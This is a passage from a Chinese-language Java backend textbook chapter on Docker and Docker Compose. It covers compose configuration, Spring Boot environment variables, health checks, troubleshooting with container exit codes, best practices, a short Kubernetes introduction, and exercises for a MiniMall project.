- `build: .` 和 `image: minimall:local` 同时出现时，Compose 用当前目录的 Dockerfile 构建镜像，并把 它命名为 `minimall:local` 。
- `environment` ：把 MySQL、Redis、RabbitMQ 的地址写成**服务名**，这是整个文件中最关键的几行（51.6 节）。密码同样引用 `.env` 中的变量，和 mysql、rabbitmq 服务用的是同一个值，保证两边一致。
- `depends_on` ：三个依赖都要求 `service_healthy` 。
- `healthcheck` ：调用 Spring Boot Actuator 的就绪端点。 `eclipse-temurin` 的 Ubuntu 版镜像自带 `curl` （Alpine 版或其他精简镜像不一定有，需要换成 `wget` 或自行安装）。 `-f` 让 curl 在 HTTP 状态码 为 4xx、5xx 时返回非 0 退出码，这正是健康检查需要的； `-sS` 不显示进度但显示错误。笔者实测，对返

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

### 回 503 的端点执行 curl -fsS ，输出 curl: (22) The requested URL returned error: 503 ，退出码 22，健康检查判定为失败。 start\_period: 60s 给 Spring Boot 启动留出时间。

- stop\_grace\_period: 30s ： docker compose stop 先发 SIGTERM，等待这么久仍未退出再发 SIGKILL，

### 默认只有 10 秒。Spring Boot 3.4 起默认开启优雅停机，本工程把每个阶段的最长等待时间设为 20 秒， Docker 的等待时间必须比它长，否则正在处理的请求会在优雅停机途中被强行打断。

- deploy.resources.limits.memory: 1g ：容器最多使用 1 GB 内存，配合镜像中的 - XX:MaxRAMPercentage=75.0 ，最大堆约为 768 MB（51.10.4 节实测）。Compose 也支持等价的服务级属 性 mem\_limit 。

### 顶层 volumes ：声明三个命名卷，实际名字带上项目名前缀，即 minimall\_mysql-data 等。

### 最佳实践 本地环境的 compose.yaml 检查清单

- 镜像使用固定的次版本标签；文件中没有 version 字段。
- 所有密码来自 .env ，用 ${VAR:?提示} 强制填写； .env.example 提交到 Git， .env 不提交。
- 有状态服务都挂载命名卷，初始化脚本和配置文件以 :ro 绑定挂载。
- 中间件的端口只绑定 127.0.0.1 ，服务器上干脆不映射；服务之间用服务名通信。
- 每个被依赖的服务都有健康检查，依赖方使用 condition: service\_healthy 。
- 应用设置内存上限， stop\_grace\_period 长于应用的优雅停机时间。

## 51.13.4 Spring Boot 一侧：配置如何接收环境变量

### compose.yaml 只负责把变量放进容器，真正读取它们的是 application.yml 中的占位符（第 30 章）：

**ch51-docker/src/main/resources/application.yml（节选）** **YAML**

spring: datasource:

 url: ${DB\_URL:jdbc:mysql://localhost:3306/minimall?serverTimezone=UTC&characterEncoding=utf8} username: ${DB\_USERNAME:minimall}

 password: ${DB\_PASSWORD:minimall123} data:

 redis: host: ${REDIS\_HOST:localhost}

 port: ${REDIS\_PORT:6379} timeout: 500ms

 connect-timeout: 500ms rabbitmq:

 host: ${RABBITMQ\_HOST:localhost} port: ${RABBITMQ\_PORT:5672}

 username: ${RABBITMQ\_USERNAME:minimall} password: ${RABBITMQ\_PASSWORD:minimall123}

 lifecycle: timeout-per-shutdown-phase: 20s

management: endpoint:

 health: show-details: always _# 本地学习环境用；生产环境改为 when-authorized（第 54 章）_ probes:

 enabled: true _# 开启 /actuator/health/liveness 与 /actuator/health/readiness_ group:

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose readiness:

 include: readinessState,db _# 就绪 = 应用已启动完成且数据库可用_

${DB\_URL:默认值} 的含义是：有环境变量 DB\_URL 就用它，没有就用冒号后面的本地默认值（默认值只用于 本地开发）。于是同一个 jar，在 IDEA 里直接运行时连接 localhost ，在 Compose 里运行时连接 mysql ， 代码和镜像都不用改，这就是“一次构建，到处运行”。

还有另一种写法：不在 application.yml 里写占位符，而是在 compose.yaml 中直接使用 Spring Boot 的 规范环境变量名，例如 SPRING\_DATASOURCE\_URL 、 SPRING\_DATA\_REDIS\_HOST 、 SPRING\_RABBITMQ\_HOST （命名 规则见第 30.9.4 节）。环境变量的优先级高于 application.yml ，所以这种写法总能生效，第 52 章讲生产 配置时会用到它。笔者在本机验证时就用 SPRING\_RABBITMQ\_VIRTUALHOST=book\_ch51 把应用指向了自己的虚拟 主机。两种方式可以混用；本章选择短变量名，是因为它与框架无关、同一个值可以在多处引用，也与第 44 章、第 65 章的写法保持一致。

management 部分配置了 app 健康检查要用的**就绪端点**：只包含“应用已启动完成”和“数据库可用”两项。 为什么不把 Redis 也算进去？浏览计数在 Redis 故障时只是少记几次，商品详情照样能返回 （ ProductViewCounter 捕获异常后只记 WARN，第 44 章 44.16.2 节）；如果 Redis 一抖动应用就被判为不 健康，反而放大了故障。笔者在没有 Redis 的电脑上运行时，真实结果正好说明了这一点：

GET /actuator/health → 503 {"status":"DOWN", ... "redis":{"status":"DOWN", ...}} GET /actuator/health/readiness → 200 {"status":"UP","components":{"db":{"status":"UP", ...}}} GET /api/products/15 → 200 {"id":15,"name":"机械键盘 K87 红轴","price":459.00, ...}

（这里把三次请求的真实结果整理在一起，并省略了部分字段。）在 Compose 环境中三个中间件都 在， /actuator/health 的 db 、 redis 、 rabbit 都会是 UP 。

### 51.13.5 启动与验证

**Shell**

cp .env.example .env _# Windows PowerShell：Copy-Item .env.example .env_ docker compose up -d --build

第一次执行要下载四个镜像、在镜像里下载 Maven 依赖，需要几分钟。 up 的示例输出（节选，省略了构建 过程、每行行首的状态符号与耗时）：

 Network minimall\_default Created Volume minimall\_mysql-data Created

 Volume minimall\_redis-data Created Volume minimall\_rabbitmq-data Created

 Container minimall-redis-1 Healthy Container minimall-mysql-1 Healthy

 Container minimall-rabbitmq-1 Healthy Container minimall-app-1 Started

可以清楚地看到顺序：三个中间件先变为 Healthy ，app 才启动。查看状态（示例输出，省略了 IMAGE、 COMMAND、CREATED 列）：

**Shell**

docker compose ps

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

| NAME SERVICE | STATUS | PORTS |
| --- | --- | ---: |
| minimall-app-1 app | Up 41 seconds (healthy) | 0.0.0.0:8080-\>8080/tcp |
| minimall-mysql-1 mysql | Up 2 minutes (healthy) | 127.0.0.1:3306-\>3306/tcp, 33060/tcp |
| minimall-rabbitmq-1 rabbitmq | Up 2 minutes (healthy) | 127.0.0.1:5672-\>5672/tcp, ... |
| minimall-redis-1 redis | Up 2 minutes (healthy) | 127.0.0.1:6379-\>6379/tcp |

### docker compose logs mysql 中能看到初始化脚本被执行（示例输出，节选，省略了每行开头的服务名前缀和 时间）：

\[Note\] \[Entrypoint\]: Creating database minimall \[Note\] \[Entrypoint\]: Creating user minimall

\[Note\] \[Entrypoint\]: Giving user minimall access to schema minimall \[Note\] \[Entrypoint\]: /usr/local/bin/docker-entrypoint.sh: running /docker-entrypoint-initdb.d/ 01-minimall-seed.sql

\[Note\] \[Entrypoint\]: Stopping temporary server \[Note\] \[Entrypoint\]: Temporary server stopped

\[Note\] \[Entrypoint\]: MySQL init process done. Ready for start up.

### 然后逐个验证（Windows PowerShell 5.1 中把 curl 写成 curl.exe ，因为 curl 是 Invoke-WebRequest 的 别名）：

**Shell**

curl http://localhost:8080/actuator/health _# db、redis、rabbit 均为 UP_ curl http://localhost:8080/api/products/15 _# 来自初始化 SQL 的商品_

curl http://localhost:8080/api/products/15/views _# Redis 中的浏览量_ docker compose logs -f app _# 每访问一次详情，出现一行消费日志_

### 商品接口返回的数据与笔者在本机实测的结果相同： {"id":15,"name":"机械键盘 K87 红 轴","price":459.00,"stock":80,"status":"ON\_SALE"} 。应用日志中，RabbitMQ 监听器收到浏览事件后打 印的那一行，真实输出是这样的（省略了时间、进程号和线程名）：

INFO ... c.e.minimall.mq.ProductViewedListener : received product viewed event, productId=15

最后打开 http://localhost:15672 ，用 .env 中的 RabbitMQ 账号登录，在 Queues 页面能看到应用声明 的 quorum 队列 minimall.product.viewed ，在 Connections 页面能看到来自 app 容器的连接。至此， “一条命令运行完整环境”的目标就实现了。数据卷持久化与容器重建的演示留给本章的迷你项目（51.18 节）。

### 51.14 常用排查方法与容器退出码 MUST KNOW

## 51.14.1 排查顺序

### 容器出问题时，按“由外到内”的顺序收集证据，每一步都有对应的命令：

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

### docker compose ps -a

看状态：Up、Exited（退出码）、Restarting、unhealthy

### docker compose logs 服务名

看最后几十行：Exception、ERROR、Caused by

### docker inspect 容器名

看 State（ExitCode、OOMKilled、Health）、Mounts、Networks

### docker compose exec 服务名 命令

进容器验证：环境变量、主机名解析、端口、文件权限

### docker stats 与 docker events

看资源占用，以及 OOM、重启等事件

### 几条最常用的命令：

**Shell**

```
docker compose ps -a
docker compose logs --tail 100 app
```

`docker inspect -f '{{.State.ExitCode}} {{.State.OOMKilled}} {{.RestartCount}}' minimall-app-1` ` docker inspect -f '{{json .State.Health}}' minimall-app-1      `_# 最近几次健康检查的结果_ `docker compose exec app env` _# 容器里实际的环境变量_

` docker compose exec app getent hosts mysql                      `_# 服务名能否解析_ ` docker stats --no-stream                                        `_# 各容器的_`  CPU  `_与内存占用_ ` docker events --since 10m                                       `_# 最近_`  10  `_分钟的事件_

### `{{json .State.Health}}` 的输出中保存了最近几次检查命令的输出和退出码，健康检查失败时先看它。示例

### 输出（节选，省略了时间字段）：

**JSON**

```
{"Status":"unhealthy","FailingStreak":6,"Log":[{"ExitCode":22,"Output":"curl: (22) The requested URL returned error: 503\n"}]}
```

## 51.14.2 退出码速查

### 容器退出时， `docker ps -a` 中 `Exited (N)` 的 N 就是 1 号进程的退出码。大于 128 的退出码有一个固定规

### 律：128 + 信号编号，表示进程是被信号终止的（信号的含义见第 50 章）。

| **退出码** | **含义** | **常见原因** |
| ---: | --- | --- |
| 0 | 主进程正常结束 | 一次性任务执行完毕；基础镜像没有长期运行的主进程（51.5.4节） |
| 1 | 应用报错退出 | Spring Boot 启动失败（ `APPLICATION FAILED TO START` ）、配置错误 |
| 3 | JVM 因 `ExitOnOutOfMemoryError` 退出 | 堆内存溢出（第 15 章） |

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

| **退出码** | **含义** | **常见原因** |
| ---: | --- | --- |
| 125 | `docker run` 命令自身出错（这是命令的返回值，不是容器的） | 参数写错、端口冲突等，容器的命令根本没有执行 |
| 126 | 命令无法执行 | 脚本没有执行权限 |
| 127 | 命令找不到 | 程序名写错、镜像里没有这个程序、CMD 被意外替换（51.9.2节） |
| 137 | 128 + 9，被 SIGKILL 杀死 | 超过内存上限被内核杀掉（ `OOMKilled` 为 `true` ）； `dockerkill` ； `docker stop` 等待超时 |
| 143 | 128 + 15，收到 SIGTERM 后退出 | `docker stop` 正常停止了 Java 应用 |

两点说明。第一，**143 对 Java 应用来说通常是正常的**：JVM 收到 SIGTERM 后执行关闭钩子（Spring 的优 雅停机就在其中），然后以 143 退出；MySQL、Redis 处理 SIGTERM 后以 0 退出，所以 `docker compose` `stop` 之后看到 app 是 `Exited (143)` 、mysql 是 `Exited (0)` ，都不用担心。第二，**137 要看** `OOMKilled` ： 为 `true` 说明是内存超限，为 `false` 则是被人或被 `docker stop` 的超时强制杀掉的。

**调试训练** **应用容器连不上 MySQL** **现象（Symptom）**： `docker compose up -d` 后，mysql 是 `healthy` ，app 一直是 `(unhealthy)` ；调 用 `GET /api/products/15` 返回 500。

**错误信息（Error Message）**： `docker compose logs app` 中的关键几行。下面是笔者在本机把应用指 向一个没有服务监听的 `localhost:3306` 时的真实输出（节选）：

```
WARN ... o.s.b.a.jdbc.DataSourceHealthIndicator   : DataSource health check failed...
Caused by: com.mysql.cj.jdbc.exceptions.CommunicationsException: Communications link failure
The last packet sent successfully to the server was 0 milliseconds ago. The driver has not receivedany packets from the server.
...
Caused by: java.net.ConnectException: Connection refused: getsockopt
```

（这是 Windows 上的输出；在 Linux 容器中，最后一行的文字可能略有不同，但都包含 `Connection` `refused` 。）

**可能原因（Possible Causes）**：1. JDBC URL 的主机名写成了 `localhost` ，或者根本没有设置 `DB_URL` ，用了 `application.yml` 中的本地默认值；2. MySQL 还没有准备好（没有使用 `service_healthy` ）；3. 服务名写错，日志中会是 `UnknownHostException` ；4. 用户名或密码不对，日志 中会是 `Access denied for user` ；5. 两个容器不在同一个网络中。

**排查过程（Investigation）**：1. 看异常类型： `Connection refused` 说明“找到了主机，但那个端口上 没有人”，排除了 3 和 4。2. mysql 已经 healthy，排除 2。3. 查看容器里的实际配置： `docker` `compose exec app env` ，输出中没有 `DB_URL` 。4. 打开 `compose.yaml` ，app 服务的 `environment` 中漏 写了 `DB_URL` 。

**根本原因（Root Cause）**：没有 `DB_URL` 时，应用使用默认值 `jdbc:mysql://localhost:3306/minimall?...` 。在 app 容器里， `localhost` 是 app 容器自己，它的 3306 端口上什么都没有（51.6 节）。

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

**修复（Fix）**：在 app 服务中把地址写成服务名，然后 `docker compose up -d` （Compose 发现配置变 化，只重建 app 容器）：

**YAML**

```
    environment:
      DB_URL: jdbc:mysql://mysql:3306/minimall?serverTimezone=UTC&characterEncoding=utf8
```

**预防（Prevention）**：容器里的配置一律写服务名；就绪检查包含数据库，问题会立刻表现为 `unhealthy` ，而不是等到用户请求时才暴露；修改 compose 文件后用 `docker compose config` 检查最 终配置。

**调试训练** **容器反复重启，退出码 137** **现象（Symptom）**：app 容器运行几分钟到几十分钟后就自动重启一次， `docker compose ps` 中的 `Up` 时间总是很短。

**错误信息（Error Message）**：应用日志里没有任何异常，最后一行还是正常的业务日志，像是被“掐 断”了。 `docker inspect` 的示例输出：

**Shell**

```
docker inspect -f '{{.State.ExitCode}} {{.State.OOMKilled}} {{.RestartCount}}' minimall-app-1
137 true 5
```

**可能原因（Possible Causes）**：1. 进程总内存超过了容器的内存上限，被内核的 OOM Killer 杀死；2. 宿主机整体内存不足；3. 有人或有脚本执行了 `docker kill` 。

**排查过程（Investigation）**：1. `OOMKilled` 为 `true` ，确定是内存超限，并且是被内核直接杀死的，所 以 JVM 来不及打印任何东西。2. `docker stats --no-stream` 看到 app 的内存使用一直贴近 `1GiB` 的上 限。3. 检查 JVM 参数：同事为了“提高性能”，在 compose.yaml 中加了 `JAVA_TOOL_OPTIONS: "-` `Xmx1g"` ，它整体替换了镜像中的默认值。

**根本原因（Root Cause）**：堆的上限等于整个容器的内存上限，再加上元空间、线程栈、直接内存等非 堆内存，进程总内存必然超过 1 GB。超过 cgroup 限制时，内核直接发送 SIGKILL，退出码 128 + 9 = 137。注意这和 JVM 自己的堆溢出不同：堆溢出时 JVM 会打印 `OutOfMemoryError` ，在 `ExitOnOutOfMemoryError` 下以退出码 3 结束。

**修复（Fix）**：删掉 `-Xmx1g` ，恢复镜像中的 `-XX:MaxRAMPercentage=75.0` ，让堆跟随容器上限自动计 算；如果应用确实需要更大的堆，就同时提高 `deploy.resources.limits.memory` 。 **预防（Prevention）**：容器中优先用百分比参数，不要让 `-Xmx` 接近容器上限；通过第 54 章的 JVM 指标监控堆与非堆内存；重启次数 `RestartCount` 持续增长时要报警，不能让重启策略掩盖问题。

**调试训练** **exec format error** **现象（Symptom）**：在 Apple 芯片的 Mac 上构建并推送了镜像，在一台 x86 的 Linux 服务器上运 行，容器立刻退出。

**错误信息（Error Message）**（示例输出）： `docker run` 时先输出一条警告，容器的日志只有一行：

```
WARNING: The requested image's platform (linux/arm64) does not match the detected host platform(linux/amd64/v3) and no specific platform was requested
```

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

```
exec /opt/java/openjdk/bin/java: exec format error
```

### 可能原因（Possible Causes）：1. 镜像的 CPU 架构与服务器不一致；2. 入口脚本使用了 Windows 换行符或者文件损坏（报错文字会不同）。

### 排查过程（Investigation）：1. 查看镜像的架构： `docker image inspect -f`

### ` '{{.Os}}/{{.Architecture}}'  `镜像名 ，输出 `linux/arm64` 。2. 在服务器上执行 `uname -m` ，输出 `x86_64` 。

### 根本原因（Root Cause）：jar 是跨平台的，但镜像里的 `java` 命令是针对某种 CPU 编译的本地程 序。基础镜像是多架构的，在 Mac 上构建时自动选择了 arm64 版本，于是整个镜像都是 arm64 的， x86 服务器无法执行其中的程序。

### 修复（Fix）：构建时指定目标平台，或者一次构建多个平台并推送：

**Shell**

```
docker build --platform linux/amd64 -t ghcr.io/yourname/minimall:1.0.1 .
docker buildx build --platform linux/amd64,linux/arm64 -t ghcr.io/yourname/minimall:1.0.1 --push .
```

### 预防（Prevention）：正式发布的镜像由 CI 在固定的平台上构建（第 53 章）；需要支持多种机器时 构建多架构镜像。

### 51.15 Docker 最佳实践 MUST KNOW

### 把本章各节分散提到的经验汇总成一张表，编写或评审 Dockerfile 与 compose.yaml 时逐条对照：

| **实践** | **怎么做** | **为什么** |
| --- | --- | --- |
| 镜像要小 | 多阶段构建；运行阶段用 JRE； `.dockerignore` 排除无关文件； `apt-get install` 与清理缓存写在同一个 `RUN` 中 | 拉取和启动更快，攻击面更小 |
| 固定版本 | 基础镜像锁定次版本，如 `eclipse-temurin:21-jre` ；自己的镜像用不可变的版本号 | 构建可重复，问题可追溯，回滚有目标 |
| 密钥不进镜像 | 不 `COPY .env` ，不用 `ARG` / `ENV` 写密码；运行时用环境变量或Secret 注入 | 镜像会被分发和缓存，进入镜像的密钥等于公开 |
| 一个容器一个主进程 | 应用、MySQL、Redis 各自一个容器，用 Compose 编排 | 独立升级、独立扩容、独立查看日志，信号与退出码语义清晰 |
| 日志写到标准输出 | 应用只输出到 stdout/stderr，由 Docker 收集；为日志驱动设置轮转（例如 `json-file` 的 `max-size` 、 `max-file` ） | `docker logs` 和日志平台统一采集；默认的 `json-file` 驱动不轮转，日志会把磁盘写满 |
| 健康检查 | 每个服务都有 `healthcheck` ；应用提供就绪与存活端点 | 启动顺序可靠，故障能被及时发现 |
| 资源限制 | 设置内存上限，JVM 用 `MaxRAMPercentage` ；必要时限制 CPU | 一个容器失控不会拖垮整台机器 |
| 最小权限 | 以非 root 用户运行；不挂载 `docker.sock` ；中间件端口不对外 | 被攻破时把损失控制在容器内 |
| 不可变 | 不进容器修改文件，变更通过新镜像或新配置发布 | 每个环境都能从文件完全重建 |

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

| **实践** | **怎么做** | **为什么** |
| --- | --- | --- |
| 持续更新 | 定期重新构建以获得基础镜像的安全更新；用 `docker scoutcves` 、Trivy 等工具扫描漏洞 | 基础镜像中的系统库也会出现漏洞 |

为日志驱动设置轮转的 Compose 写法如下，可以加在每个服务下：

**YAML**

```
    logging:
      driver: json-file
      options:
        max-size: "10m"
        max-file: "3"
```

**开发者思维** **最佳实践也有适用范围** 这些实践针对“要交付和运行的镜像”。写一个只在本机跑一次的实验容器，没必要非 root、多阶段、 加健康检查；反过来，生产镜像缺了其中任何一条，都可能在某一天变成事故。判断标准是：**这个镜像** **会不会被别人使用、会不会长期运行、会不会接触真实数据**。只要有一个“会”，就按清单来。

### 51.16 Kubernetes 简介 ADVANCED

Docker Compose 管理的是**一台机器**上的一组容器。到了生产环境，问题变成：应用要运行 10 个副本，分 布在 5 台服务器上；某台服务器宕机时，它上面的容器要自动在别处重新启动；发布新版本时要逐个替换副 本，保证服务不中断；流量要均匀分给所有健康的副本。这就是**容器编排（Container Orchestration）**， 事实上的标准是 **Kubernetes**（常简写为 K8s）。你只需要先理解它的三个核心概念：

- **Pod**：Kubernetes 调度的最小单位，包含一个或几个共享网络和存储的容器。通常一个 Pod 里就是一个 应用容器，可以把它理解为“一个应用实例”。Pod 随时可能被删除和重建，IP 也会变。
- **Deployment**：声明“我要运行 3 个这样的 Pod，镜像是 `minimall:1.0.0` ”。Kubernetes 持续对比期 望状态与实际状态：少了就补，坏了就换；修改镜像版本后，它按滚动更新的方式逐步替换旧 Pod，出问 题时可以回滚。
- **Service**：为一组 Pod 提供一个**稳定的名字和虚拟 IP**，并在它们之间做负载均衡。其他服务访问 `minimall` 这个名字，不关心背后是哪几个 Pod——这正是 51.8 节“用名字而不是 IP”的思想。

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

### Pod 1 app 容器

| 调用方 | Service minimall |  |
| --- | --- | --- |
|  |  | 创建、替换、滚动更新 |
| 访问 minimall | 稳定的名字与虚拟 IP |  |

### Pod 2 app 容器

### Deployment minimall 期望 3 个副本

### Pod 3 app 容器

### 一个最小的清单文件，用 kubectl apply -f minimall.yaml 提交给集群：

**minimall.yaml（示意）** **YAML**

apiVersion: apps/v1 kind: Deployment

metadata: name: minimall

spec: replicas: 3

 selector: matchLabels:

 app: minimall template:

 metadata: labels:

 app: minimall spec:

 containers: - name: app

 image: ghcr.io/yourname/minimall:1.0.0 ports:

 - containerPort: 8080 env:

 - name: DB\_PASSWORD valueFrom:

 secretKeyRef: name: minimall-secrets

 key: db-password resources:

 limits: memory: 1Gi

 readinessProbe: httpGet:

 path: /actuator/health/readiness port: 8080

 livenessProbe: httpGet:

 path: /actuator/health/liveness port: 8080

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose `initialDelaySeconds:` `60`

```
---
apiVersion: v1
kind: Servicemetadata:
  name: minimallspec:
  selector:
    app: minimall
  ports:
    - port: 80
      targetPort: 8080
```

你会在里面认出本章的大部分概念：镜像与标签、环境变量、从 Secret 注入密码、内存上限。两个探针对应 Spring Boot Actuator 的健康组：**就绪探针（readinessProbe）**失败时，Pod 被暂时移出 Service 的流 量；**存活探针（livenessProbe）**失败时，容器被重启（Compose 没有这个能力，51.12.3 节）。Spring Boot 检测到自己运行在 Kubernetes 中时，会自动开启这两个端点。 `selector` 与 `labels` 是 Deployment、Service 找到 Pod 的方式，二者必须一致。

**开发者思维** **什么时候需要 Kubernetes** Kubernetes 能力强大，代价是学习和运维成本很高：网络、存储、权限、监控都要专门维护。只有一两 台服务器、几个服务的团队，用 Docker Compose 加一套部署脚本（第 52 章）往往更合适；真正需要 多机调度、自动扩缩容、频繁发布时，优先考虑云厂商的托管 Kubernetes，而不是自己搭集群。对初级 后端工程师来说，现阶段的目标是：能看懂 Deployment 和 Service 的 YAML，知道自己的镜像、健康 检查端点和配置会被怎样使用。

### 51.17 本章练习

### 一、概念题

**练习 51-1**　镜像和容器是什么关系？为什么删除容器不会删除镜像，而删除镜像之前必须先删除基于它的 容器（包括已经停止的）？

**练习 51-2**　容器为什么比虚拟机启动快、体积小？既然容器“不需要操作系统”，为什么在 Windows 上 运行 Linux 容器仍然需要 WSL 2？

**练习 51-3**　应用容器要连接 MySQL 容器，三位同学分别把 JDBC URL 的主机写成 `localhost` 、宿主机的 局域网 IP、 `mysql` （MySQL 的服务名）。分别会怎样？正确的写法需要满足什么前提？ **练习 51-4**　下面三类文件分别应该用命名卷还是绑定挂载？说明理由：（1）MySQL 的数据目录；（2） MySQL 的初始化 SQL 脚本；（3）开发时想随时修改、立刻生效的 Nginx 配置文件。 **练习 51-5**　`depends_on` 的短语法与 `condition: service_healthy` 有什么区别？配置了健康检查以后，应 用代码还需要考虑“数据库暂时不可用”的情况吗？

### 二、代码阅读题

**练习 51-6**　阅读下面的 Dockerfile，回答：（1）只修改了 `ProductService.java` ，重新构建时哪些步骤会 重新执行？（2）它还有哪些地方不符合本章的最佳实践？

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

**Dockerfile**

FROM maven:3.9-eclipse-temurin-21 AS build WORKDIR /workspace

COPY . . RUN mvn -B -q dependency:resolve dependency:resolve-plugins

RUN mvn -B -q package -DskipTests

FROM eclipse-temurin:21-jre COPY --from=build /workspace/target/minimall.jar /app/app.jar

ENV DB\_PASSWORD=minimall123 ENTRYPOINT java -jar /app/app.jar

### 练习 51-7　下面的命令想在后台启动应用并在宿主机 8080 上访问它，指出其中的问题。

**Shell**

docker run --name app -p 8080 --rm --restart always minimall:1.0.0

### 练习 51-8　某镜像的 Dockerfile 末尾如下。分别写出三条命令在容器中实际执行的命令行：（a） docker

### run minimall:1.0.0 ；（b） docker run minimall:1.0.0 --server.port=9090 ；（c） docker run -- entrypoint java minimall:1.0.0 -version 。

**Dockerfile**

ENTRYPOINT \["java", "-jar", "/app/app.jar"\] CMD \["--spring.profiles.active=prod"\]

### 练习 51-9　项目目录下 .env 的内容是 DB\_PASSWORD=secret1 ，执行命令的终端里设置了环境变量 DB\_PASSWORD=secret2 ， app.env 文件的内容是 DB\_PASSWORD=secret3 ， LOG\_LEVEL 在任何地方都没有设置。 容器里的 DB\_PASSWORD 和 LOG\_LEVEL 分别是多少？

**YAML**

services: app:

 image: minimall:local env\_file: app.env

 environment: DB\_PASSWORD: ${DB\_PASSWORD:-secret4}

 LOG\_LEVEL: ${LOG\_LEVEL:-INFO}

## 三、编程练习

### 练习 51-10　为任意一个 Spring Boot 3.5 工程（例如第 30 章的迷你项目）编写多阶段 Dockerfile，要

### 求：jar 名固定；以非 root 用户运行；最大堆为容器内存上限的 70%；在 Dockerfile 中用 HEALTHCHECK 指 令调用 /actuator/health/liveness ，每 15 秒检查一次，启动宽限期 60 秒。

### 练习 51-11　为本章 compose.yaml 中的 Redis 加上密码：密码来自 .env 中的 REDIS\_PASSWORD ；Redis 的健康检查要带上密码；应用通过 REDIS\_PASSWORD 环境变量读取密码。写出需要修改的部分，并说明 $$ 在 其中的作用。

### 练习 51-12　不使用 Compose，只用 docker 命令手工搭建与 51.13 节等价的环境：创建网络，启动 MySQL（命名卷 + 只读挂载初始化脚本）、Redis、RabbitMQ 和应用。写出完整的命令序列，以及把环境 （包括数据）彻底清理干净的命令。

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

## 四、调试练习

### 练习 51-13　环境已经运行了一周。你在 docker/mysql/init/01-minimall-seed.sql 末尾增加了一张 coupons 表，执行 docker compose up -d 后查询它：

mysql\> SELECT COUNT(\*) FROM coupons; ERROR 1146 (42S02): Table 'minimall.coupons' doesn't exist

### docker compose logs mysql 中也找不到 running /docker-entrypoint-initdb.d/... 这一行。分析原因并给 出修复方法。

### 练习 51-14　为了安全，你把 .env 中的 RABBITMQ\_PASSWORD 改成了一个新密码，执行 docker compose up -d 。之后 app 容器一直在重启， docker compose ps 显示 Restarting (1) ，日志如下（笔者在本机用错误 密码复现的真实输出，节选）：

ERROR ... o.s.a.r.l.SimpleMessageListenerContainer : Consumer received fatal exception on startup ...

ERROR ... o.s.boot.SpringApplication : Application run failed

org.springframework.context.ApplicationContextException: Failed to start bean 'org.springframework.amqp.rabbit.config.internalRabbitListenerEndpointRegistry'

... Caused by: com.rabbitmq.client.AuthenticationFailureException: ACCESS\_REFUSED - Login was refused using authentication mechanism PLAIN. For details see the broker logfile.

### 分析根本原因，给出两种修复方法。

### 练习 51-15　某同事的 Dockerfile 最后一行是 ENTRYPOINT java -jar /app/app.jar 。他发现 docker

### compose stop app 总要等十几秒才返回，之后 docker compose ps -a 显示 app 是 Exited (137) ，日志里也 没有出现 Commencing graceful shutdown 。请解释原因并修复。

**练习 51-16**　为了“更严格”地检查 MySQL，有人把健康检查改成了下面的写法，执行 docker compose up -d 时终端打印了一条警告 The "MYSQL\_ROOT\_PASSWORD" variable is not set. Defaulting to a blank string. （假设 .env 中没有这个变量，它只写在 mysql 服务的 environment 中且是一个固定值）。为什么 会有这条警告？应该怎样改？

**YAML**

 healthcheck: test: \["CMD-SHELL", "mysqladmin ping -h 127.0.0.1 -uroot -p$MYSQL\_ROOT\_PASSWORD"\]

## 五、实践任务

**练习 51-17**　镜像体积对比：写一个“单阶段”Dockerfile（ FROM maven:3.9-eclipse-temurin-21 ，在同一 个镜像里打包并直接 java -jar 运行），再用本章的多阶段 Dockerfile 构建同一个工程。用 docker images 和 docker image history 比较两个镜像的体积，找出体积差异主要来自哪几层，并写一段不超过 200 字的 结论。

### 练习 51-18　构建缓存实验：用本章的 Dockerfile 连续构建三次——不修改任何文件、只修改一个 Java 文

### 件、在 pom.xml 中增加一个依赖，记录每次的耗时以及哪些步骤显示为 CACHED 。再换成练习 51-6 中 COPY . . 的写法重复实验，对比结果。

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

### 51.18 迷你项目：用 Docker Compose 一键运行完整 MiniMall 环境

**需求**

团队希望新成员在拿到代码后的十分钟内，就能在自己的电脑上运行与其他人完全一致的 MiniMall 后端环 境，不需要安装 MySQL、Redis、RabbitMQ，也不需要本机有 JDK 和 Maven。你的任务是把本章的成果 整理成一个可以交付的工程，并演示数据卷持久化与容器重建。

**功能清单**

1. 一个最小的 MiniMall 应用： `GET /api/products/{id}` 查询 MySQL、Redis 浏览量加 1、向 RabbitMQ

发布浏览事件； `GET /api/products/{id}/views` 查询浏览量；Actuator 提供健康检查与就绪端点。

2. 多阶段 Dockerfile 与 `.dockerignore` 。
3. `compose.yaml` ：app、mysql、redis、rabbitmq 四个服务，健康检查、依赖条件、命名卷、初始化 SQL、资源限制齐全。
4. `.env.example` 与 README：写明运行步骤、验证方法、常用命令与常见问题。
5. 一份演示记录：持久化与重建实验的命令和结果。

**技术要求**

- 版本遵循本书基线： `mysql:8.4` 、 `redis:7.4` 、 `rabbitmq:4.1-management` 、 `maven:3.9-eclipse-temurin-`

`21` 、 `eclipse-temurin:21-jre` ，Spring Boot 3.5.16； `compose.yaml` 不写 `version` 字段。

- 应用以非 root 用户运行，JVM 使用 `-XX:MaxRAMPercentage=75.0` ，时区为 UTC。
- 仓库中不出现任何真实密码：密码只在 `.env` 中， `.env` 被 Git 和 Docker 同时忽略。
- 中间件端口只绑定 `127.0.0.1` ；应用通过服务名连接中间件。
- 初始化 SQL 使用第 20 章的 MiniMall 标准表结构与种子数据。

**实现步骤提示**

1. 复制第 30 章的工程骨架，加入 web、actuator、MyBatis、MySQL 驱动、data-redis、amqp 依赖，按

51.13.4 节编写 `application.yml` ； `pom.xml` 中设置 `<finalName>minimall</finalName>` 。

